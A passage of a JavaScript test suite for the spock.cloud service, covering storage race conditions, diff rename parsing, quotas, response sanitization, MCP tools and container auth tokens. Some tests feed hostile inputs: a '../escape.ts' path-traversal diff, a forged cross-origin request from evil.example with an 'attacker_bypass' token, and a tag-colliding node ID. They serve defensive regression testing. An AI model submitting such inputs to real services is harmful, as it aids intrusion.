    globalThis.WebSocketPair = class {
      constructor() {
        const client = new FakeWS();
        const server = new FakeWS();
        return { 0: client, 1: server };
      }
    };
    globalThis.Response = class extends origResp {
      constructor(body, init) {
        if (init && init.status === 101) {
          super(null, { status: 200 });
          this._wsStatus = 101;
          this.webSocket = init.webSocket;
          return;
        }
        super(body, init);
      }
      get status() { return this._wsStatus ?? super.status; }
    };

    try {
      const { NodeHub } = await import("../src/node_hub.ts");
      const sockets = [];
      const ctx = {
        acceptWebSocket(ws, tags = []) {
          sockets.push({ ws, tags });
        },
        getWebSockets(tag) {
          return sockets
            .filter((s) => !s.ws.closedWith && (!tag || s.tags.includes(tag)))
            .map((s) => s.ws);
        },
      };
      const hub = new NodeHub(ctx, {});

      // Connect a node whose node_id starts with "tok:" — must NOT collide with tok:<tokenId> tag!
      await hub.fetch(
        new Request("https://spock.cloud/ws/node?node_id=tok:collide-1&token_id=real-tok", {
          headers: { upgrade: "websocket" },
        }),
      );
      assert.deepEqual(sockets[0].tags, ["node:tok:collide-1", "tok:real-tok"]);

      // Start an RPC on that socket, then replace it with a newer connection for the exact same node_id.
      const ws1 = sockets[0].ws;
      const rpcSentPromise = ws1.nextSent();
      const rpcPromise = hub.fetch(
        new Request("http://nodehub/rpc", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ node_id: "tok:collide-1", method: "ping", timeout_ms: 30_000 }),
        }),
      );
      await rpcSentPromise;

      // Reconnect with same node_id -> must fail pending RPC immediately and close old socket with 4000.
      const reconnect = await hub.fetch(
        new Request("https://spock.cloud/ws/node?node_id=tok:collide-1&token_id=real-tok-2", {
          headers: { upgrade: "websocket" },
        }),
      );
      assert.equal(reconnect.status, 101);
      assert.equal(ws1.closedWith?.code, 4000);
      const rpcRes = await rpcPromise;
      assert.equal(rpcRes.status, 504);
      const rpcBody = await rpcRes.json();
      assert.match(rpcBody.error, /replaced by newer connection/);
    } finally {
      globalThis.WebSocketPair = origWSP;
      globalThis.Response = origResp;
    }
  });

  it("R4-D-04 & R4-D-05: Storage CAS retry loops on jobs/findings/appendLog and 120s dedup claim lease", async () => {
    const {
      SpockStorage,
      MemoryKeystoneTable,
      FINDING_DEDUP_CLAIM_LEASE_MS,
    } = await import("../src/storage.ts");

    const jobsTable = new MemoryKeystoneTable();
    const findingsTable = new MemoryKeystoneTable();
    const configTable = new MemoryKeystoneTable();
    const makeStore = () =>
      new SpockStorage({
        artifacts: new MemoryKeystoneTable(),
        jobs: jobsTable,
        deviceTokens: new MemoryKeystoneTable(),
        config: configTable,
        findings: findingsTable,
      });

    const storage = makeStore();

    // 1. [R4-D-04] updateJobProgress vs cancelJob race: CAS retry sees cancelled and never resurrects ["active", jobId].
    await storage.createJob({
      id: "job-cas-1",
      kind: "test",
      spec: "a.spock",
      user: "alice",
      shardsRequested: 4,
    });
    const origJobsPut = jobsTable.put.bind(jobsTable);
    let injectedCancel = false;
    jobsTable.put = async (key, value, options) => {
      if (!injectedCancel && key[0] === "job_by_id" && key[1] === "job-cas-1" && options?.expected) {
        injectedCancel = true;
        // Concurrent cancel wins before updateJobProgress's CAS write!
        await storage.cancelJob("job-cas-1", "concurrent cancel");
      }
      return origJobsPut(key, value, options);
    };
    await storage.updateJobProgress("job-cas-1", { shardsCompleted: 2, summary: "stale progress" });
    jobsTable.put = origJobsPut;
    assert.equal((await storage.getJob("job-cas-1"))?.status, "cancelled");
    assert.equal((await jobsTable.get(["active", "job-cas-1"])).found, false, "must not resurrect active row");

    // 2. [R4-D-04] finishJob vs cancelJob race: finishJob returns null and does not overwrite cancelled.
    await storage.createJob({
      id: "job-cas-2",
      kind: "test",
      spec: "b.spock",
      user: "alice",
      shardsRequested: 2,
    });
    let injectedCancel2 = false;
    jobsTable.put = async (key, value, options) => {
      if (!injectedCancel2 && key[0] === "job_by_id" && key[1] === "job-cas-2" && options?.expected) {
        injectedCancel2 = true;
        await storage.cancelJob("job-cas-2", "cancel beat finish");
      }
      return origJobsPut(key, value, options);
    };
    const finishRes = await storage.finishJob("job-cas-2", {
      status: "passed",
      shardsCompleted: 2,
      wallMs: 500,
      runnerIds: ["r1"],
      summary: "passed late",
    });
    jobsTable.put = origJobsPut;
    assert.equal(finishRes, null);
    assert.equal((await storage.getJob("job-cas-2"))?.status, "cancelled");

    // 3. [R4-D-04] appendLog CAS across two independent SpockStorage instances sharing one table.
    const storage2 = makeStore();
    const appended = await Promise.all([
      storage.appendLog("job-log-cas", "info", "r1", "m1"),
      storage2.appendLog("job-log-cas", "info", "r2", "m2"),
      storage.appendLog("job-log-cas", "info", "r1", "m3"),
      storage2.appendLog("job-log-cas", "info", "r2", "m4"),
    ]);
    const seqs = appended.map((e) => e.seq).sort((a, b) => a - b);
    assert.deepEqual(seqs, [1, 2, 3, 4], "concurrent appendLog must allocate unique contiguous seqs");
    const allLogs = await storage.getJobLogs("job-log-cas", 0);
    assert.equal(allLogs.length, 4, "zero log entries overwritten");

    // 4. [R4-D-05] claimFindingDedupKey sets 120s TTL lease, cleared when createFinding commits.
    const dedupKey = "d".repeat(64);
    const claim = await storage.claimFindingDedupKey(dedupKey, "f-cas-1");
    assert.equal(claim.claimed, true);
    const claimMeta = findingsTable.getRowMetaForTest(["dedup", dedupKey]);
    assert.equal(claimMeta?.ttlMs, FINDING_DEDUP_CLAIM_LEASE_MS);
    assert.equal(claimMeta?.ttlMs, 120_000);

    await storage.createFinding(
      {
        id: "f-cas-1",
        repo: "acme/cas",
        baseSha: "a".repeat(40),
        bugSlug: "cas-bug",
        title: "CAS bug",
        severity: "high",
        ecosystem: "rust",
        visibility: "public",
        status: "pending_verify",
        dedupKey,
        reproCmd: "cargo test",
        reproFiles: ["tests/repro.rs"],
        fixFiles: ["src/lib.rs"],
        r2Prefix: "findings/f-cas-1",
        hasBundle: false,
        user: "alice",
        createdAt: 1000,
        updatedAt: 1000,
      },
      { dedupClaimed: true },
    );
    const committedMeta = findingsTable.getRowMetaForTest(["dedup", dedupKey]);
    assert.equal(committedMeta?.ttlMs, undefined, "committed dedup key must have no TTL");
    assert.equal(committedMeta?.expiresAt, undefined);

    // 5. [R4-D-04] updateFinding CAS retry preserves disjoint concurrent patches and cleans stale status index.
    const origFindingsPut = findingsTable.put.bind(findingsTable);
    let injectedFindingRace = false;
    findingsTable.put = async (key, value, options) => {
      if (!injectedFindingRace && key[0] === "finding_by_id" && key[1] === "f-cas-1" && options?.expected) {
        injectedFindingRace = true;
        // Concurrent update sets summary while our update transitions status -> verified.
        await storage2.updateFinding("f-cas-1", { summary: "concurrent-summary" });
      }
      return origFindingsPut(key, value, options);
    };
    const updated = await storage.updateFinding("f-cas-1", { status: "verified" });
    findingsTable.put = origFindingsPut;
    assert.equal(updated?.status, "verified");
    assert.equal(updated?.summary, "concurrent-summary", "CAS retry must preserve concurrent patch");
    const pendingList = await storage.listFindings({ status: "pending_verify" });
    assert.equal(pendingList.some((f) => f.id === "f-cas-1"), false, "stale pending_verify index removed");
    const verifiedList = await storage.listFindings({ status: "verified" });
    assert.equal(verifiedList.some((f) => f.id === "f-cas-1"), true);
  });

  it("R4-D-06: github_app.ts handles rename from/to in splitUnifiedDiffByFile and deletes old path in createCommitFromPatch", async () => {
    const { splitUnifiedDiffByFile, createTwoCommitBranchAndPr } = await import("../src/github_app.ts");

    const pureRenameDiff = [
      "diff --git a/src/old_name.ts b/src/new_name.ts",
      "similarity index 100%",
      "rename from src/old_name.ts",
      "rename to src/new_name.ts",
    ].join("\n");
    const pureSections = splitUnifiedDiffByFile(pureRenameDiff);
    assert.equal(pureSections.length, 1);
    assert.equal(pureSections[0].path, "src/new_name.ts");
    assert.equal(pureSections[0].renameFrom, "src/old_name.ts");

    // Unsafe renameFrom path must throw via assertSafeGithubRelPath
    assert.throws(() =>
      splitUnifiedDiffByFile(
        "diff --git a/../escape.ts b/src/safe.ts\nrename from ../escape.ts\nrename to src/safe.ts\n",
      ),
    );

    const renameWithEditDiff = [
      "diff --git a/src/old_mod.ts b/src/new_mod.ts",
      "similarity index 80%",
      "rename from src/old_mod.ts",
      "rename to src/new_mod.ts",
      "--- a/src/old_mod.ts",
      "+++ b/src/new_mod.ts",
      "@@ -1,2 +1,2 @@",
      " export const a = 1;",
      "-export const b = 2;",
      "+export const b = 3;",
    ].join("\n");
    const reproDiff =
      "diff --git a/tests/repro.test.ts b/tests/repro.test.ts\n--- /dev/null\n+++ b/tests/repro.test.ts\n@@ -0,0 +1 @@\n+test();\n";

    const fetchedContentPaths = [];
    const createdTrees = [];
    const createdBlobs = [];
    const mockFetch = async (url, init) => {
      const u = String(url);
      const method = init?.method ?? "GET";
      if (u.includes("/git/commits/") && method === "GET") {
        return Response.json({ sha: "base000", tree: { sha: "tree0" } });
      }
      if (u.includes("/git/trees/")) {
        return Response.json({ tree: [{ path: "src/old_mod.ts", mode: "100644" }] });
      }
      if (u.includes("/contents/")) {
        fetchedContentPaths.push(u);
        if (u.includes("src/old_mod.ts")) {
          return new Response("export const a = 1;\nexport const b = 2;\n", { status: 200 });
        }
        return new Response("not found", { status: 404 });
      }
      if (u.endsWith("/git/blobs") && method === "POST") {
        const body = JSON.parse(String(init.body));
        createdBlobs.push(body.content);
        return Response.json({ sha: `blob-${createdBlobs.length}` });
      }
      if (u.endsWith("/git/trees") && method === "POST") {
        const body = JSON.parse(String(init.body));
        createdTrees.push(body.tree);
        return Response.json({ sha: `tree-${createdTrees.length}` });
      }
      if (u.endsWith("/git/commits") && method === "POST") {
        return Response.json({ sha: `commit-${createdTrees.length}` });
      }
      if (u.endsWith("/git/refs") && method === "POST") {
        return Response.json({ ref: "refs/heads/spock/rename-fix" });
      }
      if (u.endsWith("/pulls") && method === "POST") {
        return Response.json({ number: 12, html_url: "https://github.com/acme/repo/pull/12" });
      }
      return new Response("not found", { status: 404 });
    };

    await createTwoCommitBranchAndPr("ghs_tok", "acme/repo", {
      baseSha: "base000",
      baseBranch: "main",
      branchName: "spock/rename-fix",
      bugSlug: "rename-bug",
      title: "Fix rename bug",
      reproPatch: reproDiff,
      fixPatch: renameWithEditDiff,
      body: "Summary",
      fetchImpl: mockFetch,
    });

    assert.ok(
      fetchedContentPaths.some((u) => u.includes("/contents/src/old_mod.ts?")),
      "base content must be fetched from renameFrom path",
    );
    assert.ok(
      createdBlobs.some((b) => b.includes("export const b = 3;")),
      "new renamed file blob must contain patched content",
    );
    const fixTree = createdTrees[1];
    assert.ok(
      fixTree.some((e) => e.path === "src/new_mod.ts" && typeof e.sha === "string"),
      "fix tree must create new renamed path",
    );
    assert.ok(
      fixTree.some((e) => e.path === "src/old_mod.ts" && e.sha === null && e.mode === "100644"),
      "fix tree must emit deletion entry (sha: null) for old renamed path",
    );
  });

  it("R4-A-03, R4-A-04, R4-A-07, R4-A-10, R4-A-11, R4-A-12, R4-D-02: control-plane quotas, local-node findings, CSRF, shepherdDoName, sanitization, repo connect, PATCH nulls", async () => {
    const { sha256Hex } = await import("../src/protocol.ts");
    const { handleMcpRequest } = await import("../src/mcp.ts");

    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const fakeR2 = makeFakeR2();

      // [R4-A-10] shepherdDoName lowercases and trims repo
      assert.equal(mod.shepherdDoName("  AcMe/My-Repo ", 42), "acme/my-repo#42");
      const seenShepherdNames = [];
      const shepherdEnv = {
        __tables: tables,
        GITHUB_WEBHOOK_SECRET: "whsec_r4_test",
        PR_SHEPHERD: {
          getByName(name) {
            seenShepherdNames.push(name);
            return {
              async fetch() {
                return Response.json({ state: { status: "watching" } });
              },
            };
          },
        },
      };
      const webhookPayload = JSON.stringify({
        repository: { full_name: "AcMe/My-Repo" },
        pull_request: { number: 42 },
      });
      const macKey = await crypto.subtle.importKey(
        "raw",
        new TextEncoder().encode("whsec_r4_test"),
        { name: "HMAC", hash: "SHA-256" },
        false,
        ["sign"],
      );
      const macBuf = await crypto.subtle.sign("HMAC", macKey, new TextEncoder().encode(webhookPayload));
      const macHex = Array.from(new Uint8Array(macBuf), (b) => b.toString(16).padStart(2, "0")).join("");
      const whRes = await mod.app.fetch(
        new Request("https://spock.cloud/webhooks/github", {
          method: "POST",
          headers: {
            "x-github-event": "pull_request",
            "x-hub-signature-256": `sha256=${macHex}`,
          },
          body: webhookPayload,
        }),
        shepherdEnv,
        fakeExecCtx,
      );
      assert.equal(whRes.status, 200);
      assert.deepEqual(seenShepherdNames, ["acme/my-repo#42"]);

      // [R4-A-07] CSRF middleware NEVER skips Origin/Referer check when a session cookie is present,
      // even if an Authorization: Bearer header is also attached!
      for (const cookieHdr of ["spock_gh_session=sess-tok", "CF_Authorization=cf-jwt"]) {
        const csrfRes = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/tokens", {
            method: "POST",
            headers: {
              cookie: cookieHdr,
              authorization: "Bearer spk_attacker_bypass",
              origin: "https://evil.example",
              "content-type": "application/json",
            },
            body: "{}",
          }),
          { __tables: tables },
          fakeExecCtx,
        );
        assert.equal(csrfRes.status, 403, `CSRF must block cross-origin with ${cookieHdr} + Bearer`);
      }

      // [R4-A-03] Quota enforcement:
      // 1) triggerRepoScanService counts paused campaigns for non-admin user (FOSS limit = 1) -> 429
      await storage.createCampaign({
        id: "camp-paused-1",
        repo: "acme/repo-1",
        baseSha: "a".repeat(40),
        visibility: "public",
        durationMs: 60_000,
        budgetUsd: 5,
        user: "github:bob",
        startedBy: "github:bob",
        attributedTo: "@bob",
      });
      await storage.updateCampaign("camp-paused-1", { status: "paused" });
      const scanWhilePaused = await mod.triggerRepoScanService(
        { __tables: tables },
        storage,
        () => {},
        {
          repo: "acme/repo-2",
          actor: "github:bob",
          attributedTo: "@bob",
          durationMinutes: 30,
          enforceTierForUser: { githubUserId: 202, login: "bob" },
        },
      );
      assert.equal(scanWhilePaused.status, 429, "R4-A-03: paused campaign must count toward non-admin quota");

      // 2) controlCampaignService resume enforces single-running-per-repo (409), global limit (429), and per-user tier limit (429)
      await storage.createCampaign({
        id: "camp-run-same-repo",
        repo: "acme/repo-1",
        baseSha: "a".repeat(40),
        visibility: "public",
        durationMs: 60_000,
        user: "github:carol",
      });
      await storage.updateCampaign("camp-run-same-repo", { status: "running" });
      await assert.rejects(
        () => mod.controlCampaignService({ __tables: tables }, storage, () => {}, "camp-paused-1", "resume"),
        (err) => err?.status === 409,
        "R4-A-03: resume must reject with 409 when another campaign is running on the same repo",
      );

      // Different repo running -> global maxConcurrentCampaigns (default 2) and per-user FOSS limit (1)
      await storage.updateCampaign("camp-run-same-repo", { status: "cancelled" });
      await storage.createCampaign({
        id: "camp-bob-run",
        repo: "acme/repo-other",
        baseSha: "b".repeat(40),
        visibility: "public",
        durationMs: 60_000,
        user: "github:bob",
        startedBy: "github:bob",
        attributedTo: "@bob",
      });
      await storage.updateCampaign("camp-bob-run", { status: "running" });
      await assert.rejects(
        () =>
          mod.controlCampaignService({ __tables: tables }, storage, () => {}, "camp-paused-1", "resume", undefined, {
            enforceTierForUser: { githubUserId: 202, login: "bob" },
          }),
        (err) => err?.status === 429,
        "R4-A-03: resume must enforce non-admin per-user tier maxConcurrentCampaigns (429)",
      );

      // Global maxConcurrentCampaigns = 1 blocks even operator/admin resume
      await storage.updateCampaignDefaults({ maxConcurrentCampaigns: 1 });
      await assert.rejects(
        () => mod.controlCampaignService({ __tables: tables }, storage, () => {}, "camp-paused-1", "resume"),
        (err) => err?.status === 429,
        "R4-A-03: resume must enforce global defaults.maxConcurrentCampaigns (429)",
      );
      await storage.updateCampaignDefaults({ maxConcurrentCampaigns: 5 });

      // [R4-A-11] Sanitization of non-admin responses:
      // 1) MCP spock_cloud_campaign_stop & spock_cloud_repo_scan (scope: "user")
      const leakedCampaign = {
        id: "camp-leak-1",
        repo: "acme/repo-1",
        status: "paused",
        model: "@cf/secret-model",
        gatewayId: "secret-gw",
        budgetUsd: 99,
        spentUsd: 12.34,
        repoArtifactHash: "e".repeat(64),
        nodeOwnerKey: "gh:202",
      };
      const leakedState = {
        status: "paused",
        iteration: 3,
        maxIterations: 100,
        model: "@cf/secret-model",
        budgetUsd: 99,
        spentUsd: 12.34,
        inputTokens: 5000,
        outputTokens: 2000,
        nodeOwnerKey: "gh:202",
      };
      const mcpStopRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 1,
            method: "tools/call",
            params: { name: "spock_cloud_campaign_stop", arguments: { campaign_id: "camp-paused-1", action: "pause" } },
          }),
        }),
        {
          storage,
          version: "0.18.0",
          runtimes: [],
          user: "bob",
          scope: "user",
          allowedRepos: new Set(["acme/repo-1"]),
          controlCampaign: async () => ({ campaign: leakedCampaign, state: leakedState }),
        },
      );
      const mcpStopParsed = JSON.parse((await mcpStopRes.json()).result.content[0].text);
      for (const secretKey of ["model", "gatewayId", "budgetUsd", "spentUsd", "repoArtifactHash", "nodeOwnerKey"]) {
        assert.equal(mcpStopParsed.campaign[secretKey], undefined, `spock_cloud_campaign_stop leaked campaign.${secretKey}`);
      }
      for (const secretKey of ["model", "budgetUsd", "spentUsd", "inputTokens", "outputTokens", "nodeOwnerKey"]) {
        assert.equal(mcpStopParsed.state[secretKey], undefined, `spock_cloud_campaign_stop leaked state.${secretKey}`);
      }

      const mcpScanRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 2,
            method: "tools/call",
            params: { name: "spock_cloud_repo_scan", arguments: { repo: "acme/repo-1" } },
          }),
        }),
        {
          storage,
          version: "0.18.0",
          runtimes: [],
          user: "bob",
          scope: "user",
          allowedRepos: new Set(["acme/repo-1"]),
          scanRepo: async () => ({ campaign: leakedCampaign, state: leakedState }),
        },
      );
      const mcpScanBody = await mcpScanRes.json();
      assert.equal(mcpScanBody.result.isError, true, "non-admin spock_cloud_repo_scan must be rejected");
      const mcpScanParsed = JSON.parse(mcpScanBody.result.content[0].text);
      assert.equal(mcpScanParsed.error, "campaigns can only be started by admins");

      const mcpScanAdminRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 2,
            method: "tools/call",
            params: { name: "spock_cloud_repo_scan", arguments: { repo: "acme/repo-1" } },
          }),
        }),
        {
          storage,
          version: "0.18.0",
          runtimes: [],
          user: "bob",
          scope: "user",
          isAdmin: true,
          allowedRepos: new Set(["acme/repo-1"]),
          scanRepo: async () => ({ campaign: leakedCampaign, state: leakedState }),
        },
      );
      const mcpScanAdminParsed = JSON.parse((await mcpScanAdminRes.json()).result.content[0].text);
      assert.equal(mcpScanAdminParsed.campaign.spentUsd, undefined, "admin spock_cloud_repo_scan must strip spentUsd");
      assert.equal(mcpScanAdminParsed.state.inputTokens, undefined, "admin spock_cloud_repo_scan must strip inputTokens");

      // 2) Portal POST /api/campaigns/:id/:action & POST /api/repos/scan sanitize for non-admin
      const bobSid = "sess-bob-r4-sanitize-token";
      await storage.putPortalSession(await sha256Hex(new TextEncoder().encode(bobSid)), {
        id: "s-bob",
        githubUserId: 202,
        login: "bob",
        name: "Bob",
        maintainedRepos: [
          { repo: "acme/repo-1", role: "admin", installationId: 777, private: false },
          { repo: "acme/repo-other", role: "admin", installationId: 778, private: false },
        ],
        createdAt: Date.now(),
        expiresAt: Date.now() + 3600_000,
      });
      await storage.upsertConnectedRepo({
        repo: "acme/repo-other",
        org: "acme",
        name: "repo-other",
        ecosystem: "rust",
        role: "admin",
        installationId: 778,
        preferredNodeId: "mac-studio-1",
        connected: true,
        pvrEnabled: false,
        hasSecurityMd: false,
        trigger: "manual",
        allowAutoPr: false,
        prAsDraft: true,
        maxOpenPrs: 2,
        connectedBy: "bob",
        updatedAt: Date.now(),
      });
      const portalEnv = {
        __tables: tables,
        CAMPAIGN_AGENT: {
          getByName: () => ({
            fetch: async () => Response.json({ state: leakedState }),
          }),
        },
      };
      const portalActionRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/api/campaigns/camp-paused-1/pause", {
          method: "POST",
          headers: { cookie: `spock_gh_session=${bobSid}`, origin: "https://spock.cloud" },
        }),
        portalEnv,
        fakeExecCtx,
      );
      assert.equal(portalActionRes.status, 200);
      const portalActionJson = await portalActionRes.json();
      assert.equal(portalActionJson.campaign.budgetUsd, undefined, "portal control must strip budgetUsd");
      assert.equal(portalActionJson.campaign.spentUsd, undefined, "portal control must strip spentUsd");
      assert.equal(portalActionJson.state.model, undefined, "portal control must strip state.model");
      assert.equal(portalActionJson.state.inputTokens, undefined, "portal control must strip state.inputTokens");

      const portalScanAlreadyRunningRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/api/repos/scan", {
          method: "POST",
          headers: {
            cookie: `spock_gh_session=${bobSid}`,
            origin: "https://spock.cloud",
            "content-type": "application/json",
          },
          body: JSON.stringify({ repo: "acme/repo-other" }),
        }),
        portalEnv,
        fakeExecCtx,
      );
      assert.equal(portalScanAlreadyRunningRes.status, 403, "non-admin portal /api/repos/scan must be admin-gated");
      const portalScanJson = await portalScanAlreadyRunningRes.json();
      assert.equal(portalScanJson.error, "campaigns can only be started by admins");

      const adminSidR4 = "sess-admin-r4-scan";
      await storage.putPortalSession(await sha256Hex(new TextEncoder().encode(adminSidR4)), {
        id: "s-adm-r4",
        githubUserId: 999,
        login: "adminuser",
        name: "Admin",
        maintainedRepos: [
          { repo: "acme/repo-other", org: "acme", name: "repo-other", ecosystem: "rust", role: "admin", installationId: 778, private: false, pvrEnabled: false, hasSecurityMd: false, defaultBranch: "main" },
        ],
        createdAt: Date.now(),
        expiresAt: Date.now() + 3600_000,
      });
      await storage.setUserTier(999, "admin", "bootstrap");
      const portalScanAdminRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/api/repos/scan", {
          method: "POST",
          headers: {
            cookie: `spock_gh_session=${adminSidR4}`,
            origin: "https://spock.cloud",
            "content-type": "application/json",
          },
          body: JSON.stringify({ repo: "acme/repo-other" }),
        }),
        portalEnv,
        fakeExecCtx,
      );
      assert.equal(portalScanAdminRes.status, 200, "admin portal /api/repos/scan must work");
      const portalScanAdminJson = await portalScanAdminRes.json();
      assert.equal(portalScanAdminJson.already_running, true);

      // [R4-A-12] Public & Operator MCP spock_cloud_repo_connect preserve prev.installationId and prev.preferredNodeId
      const userMcpRawTok = "spk_r4_user_mcp_tok";
      await storage.saveDeviceToken(await sha256Hex(new TextEncoder().encode(userMcpRawTok)), {
        id: "tok-r4-user",
        user: "bob",
        deviceName: "Bob MCP",
        createdAt: Date.now(),
        expiresAt: Date.now() + 3600_000,
        revoked: false,
        scope: "user",
        githubUserId: 202,
        allowedRepos: ["acme/repo-other"],
      });
      const pubConnRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: {
            authorization: `Bearer ${userMcpRawTok}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 10,
            method: "tools/call",
            params: { name: "spock_cloud_repo_connect", arguments: { repo: "acme/repo-other", trigger: "nightly" } },
          }),
        }),
        { __tables: tables },
        fakeExecCtx,
      );
      assert.equal(pubConnRes.status, 200);
      const afterPubConn = await storage.getConnectedRepo("acme/repo-other");
      assert.equal(afterPubConn?.trigger, "nightly");
      assert.equal(afterPubConn?.installationId, 778, "public MCP spock_cloud_repo_connect must preserve installationId");
      assert.equal(afterPubConn?.preferredNodeId, "mac-studio-1", "public MCP spock_cloud_repo_connect must preserve preferredNodeId");

      const opConnRes = await mod.app.fetch(
        new Request("http://127.0.0.1/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 11,
            method: "tools/call",
            params: { name: "spock_cloud_repo_connect", arguments: { repo: "acme/repo-other", trigger: "on_push" } },
          }),
        }),
        { __tables: tables },
        fakeExecCtx,
      );
      assert.equal(opConnRes.status, 200);
      const afterOpConn = await storage.getConnectedRepo("acme/repo-other");
      assert.equal(afterOpConn?.trigger, "on_push");
      assert.equal(afterOpConn?.installationId, 778, "operator MCP spock_cloud_repo_connect must preserve installationId");
      assert.equal(afterOpConn?.preferredNodeId, "mac-studio-1", "operator MCP spock_cloud_repo_connect must preserve preferredNodeId");

      // [R4-A-04] CampaignAgent submitAndVerifyFinding omits sentinel "local-node" repo_artifact_hash
      // and sets verify_now: false for private local-node campaigns so findings submit cleanly!
      await storage.createCampaign({
        id: "camp-local-1",
        repo: "acme/private-local",
        baseSha: "c".repeat(40),
        visibility: "private",
        durationMs: 60_000,
        user: "bob",
      });
      const agentStore = new Map();
      let verifierCalled = false;
      const agentCtx = {
        waitUntil() {},
        storage: {
          get: async (k) => agentStore.get(k),
          put: async (k, v) => { agentStore.set(k, v); },
          setAlarm: async () => undefined,
          deleteAlarm: async () => undefined,
        },
      };
      let aiCall = 0;
      const agentEnv = {
        __tables: tables,
        SNAPSHOTS: fakeR2,
        VERIFIER_SANDBOX: {
          getByName() {
            verifierCalled = true;
            throw new Error("VERIFIER_SANDBOX must NOT be called for private local-node finding");
          },
        },
        AI: {
          async run() {
            aiCall += 1;
            if (aiCall === 1) {
              return {
                response: "",
                tool_calls: [
                  {
                    id: "tc-submit",
                    name: "submit_finding",
                    arguments: {
                      bug_slug: "local-node-bug",
                      title: "Local node finding",
                      severity: "high",
                      repro_cmd: "cargo test --test repro_bug",
                      repro_patch: VALID_REPRO_PATCH,
                      fix_patch: VALID_FIX_PATCH,
                      report_md: "Found on local node.",
                    },
                  },
                ],
                usage: { prompt_tokens: 100, completion_tokens: 50 },
              };
            }
            return { response: "done", tool_calls: [], usage: { prompt_tokens: 10, completion_tokens: 5 } };
          },
        },
      };
      const agent = new mod.CampaignAgent(agentCtx, agentEnv);
      const startRes = await agent.fetch(
        new Request("http://campaign/start", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            campaignId: "camp-local-1",
            repo: "acme/private-local",
            baseSha: "c".repeat(40),
            visibility: "private",
            ecosystem: "rust",
            repoArtifactHash: "local-node",
            budgetUsd: 5,
            durationMs: 60_000,
          }),
        }),
      );
      assert.equal(startRes.status, 200);
      await agent.alarm();
      assert.equal(verifierCalled, false, "private local-node finding must not attempt cloud verify_now");
      const localFindings = await storage.listFindings({ campaignId: "camp-local-1" });
      assert.equal(localFindings.length, 1, "R4-A-04: local-node finding must submit cleanly");
      assert.equal(localFindings[0].repoArtifactHash, undefined, "sentinel 'local-node' must be omitted");
      assert.equal(localFindings[0].status, "pending_verify");

      // [R4-D-02] handlePatchFinding treats null as absent for body.pr_url and body.status
      const patchNullRes = await mod.app.fetch(
        new Request(`http://127.0.0.1/v1/findings/${localFindings[0].id}`, {
          method: "PATCH",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ status: null, pr_url: null, summary: "patched with nulls" }),
        }),
        { __tables: tables },
        fakeExecCtx,
      );
      assert.equal(patchNullRes.status, 200, "R4-D-02: PATCH finding must treat null status/pr_url as absent");
      const patchedFinding = (await patchNullRes.json()).finding;
      assert.equal(patchedFinding.summary, "patched with nulls");
      assert.equal(patchedFinding.status, "pending_verify");
    });
  });

  it("R4-B-06 & R4-B-10: VerifierSandbox and SpockRunner wire per-container secret tokens via env and Bearer auth across all /internal/* calls", async () => {
    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const fakeR2 = makeFakeR2();
      const repoHash = "a".repeat(64);
      const specHash = "b".repeat(64);
      await storage.putArtifact(repoHash, "repo-tar", "repo.tar.gz", new TextEncoder().encode("tar-bytes"));
      await storage.putArtifact(specHash, "spec", "app.spock", new TextEncoder().encode("spec-bytes"));
      await fakeR2.put("snapshots/wasi-1", new Uint8Array([1, 2, 3]));
      await fakeR2.put("snapshots/cwasm-1", new Uint8Array([4, 5, 6]));
      await storage.saveSnapshotMeta({
        id: "wasi-1",
        kind: "wasi-state",
        wasmHash: specHash,
        r2Key: "snapshots/wasi-1",
        size: 3,
        user: "op",
        createdAt: Date.now(),
      });
      await storage.saveSnapshotMeta({
        id: "cwasm-1",
        kind: "cwasm",
        wasmHash: specHash,
        r2Key: "snapshots/cwasm-1",
        size: 3,
        user: "op",
        createdAt: Date.now(),
      });

      // 1. VerifierSandbox: cold start injects SPOCK_VERIFIER_TOKEN, persists in DO storage, sends Bearer on all /internal/*
      const verifierStorage = new Map();
      let verifierStartEnv = null;
      const verifierInternalCalls = [];
      let verifierRunning = false;
      const verifierPort = {
        async fetch(url, init) {
          const u = new URL(String(url));
          if (u.pathname === "/health") return Response.json({ ok: true });
          const auth = new Headers(init?.headers).get("authorization");
          verifierInternalCalls.push({ pathname: u.pathname, method: init?.method ?? "GET", auth });
          if (u.pathname === "/internal/artifacts/check") {
            return Response.json({ present: [], missing: [repoHash] });
          }
          return Response.json({ ok: true });
        },
      };
      const makeVerifierCtx = () => ({
        id: { toString: () => "verifier-do-1" },
        waitUntil() {},
        storage: {
          get: async (k) => verifierStorage.get(k),
          put: async (k, v) => { verifierStorage.set(k, v); },
        },
        container: {
          get running() { return verifierRunning; },
          images: { verifier: "verifier-img:v1" },
          start(opts) {
            verifierStartEnv = opts.env;
            verifierRunning = true;
          },
          destroy: async () => { verifierRunning = false; },
          setInactivityTimeout: async () => {},
          monitor: () => new Promise(() => {}),
          getTcpPort: () => verifierPort,
        },
      });

      const verifier1 = new mod.VerifierSandbox(makeVerifierCtx(), { __tables: tables, SNAPSHOTS: fakeR2 });
      const vRes1 = await verifier1.fetch(
        new Request("http://verifier/internal/verify", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ repo_artifact_hash: repoHash }),
        }),
      );
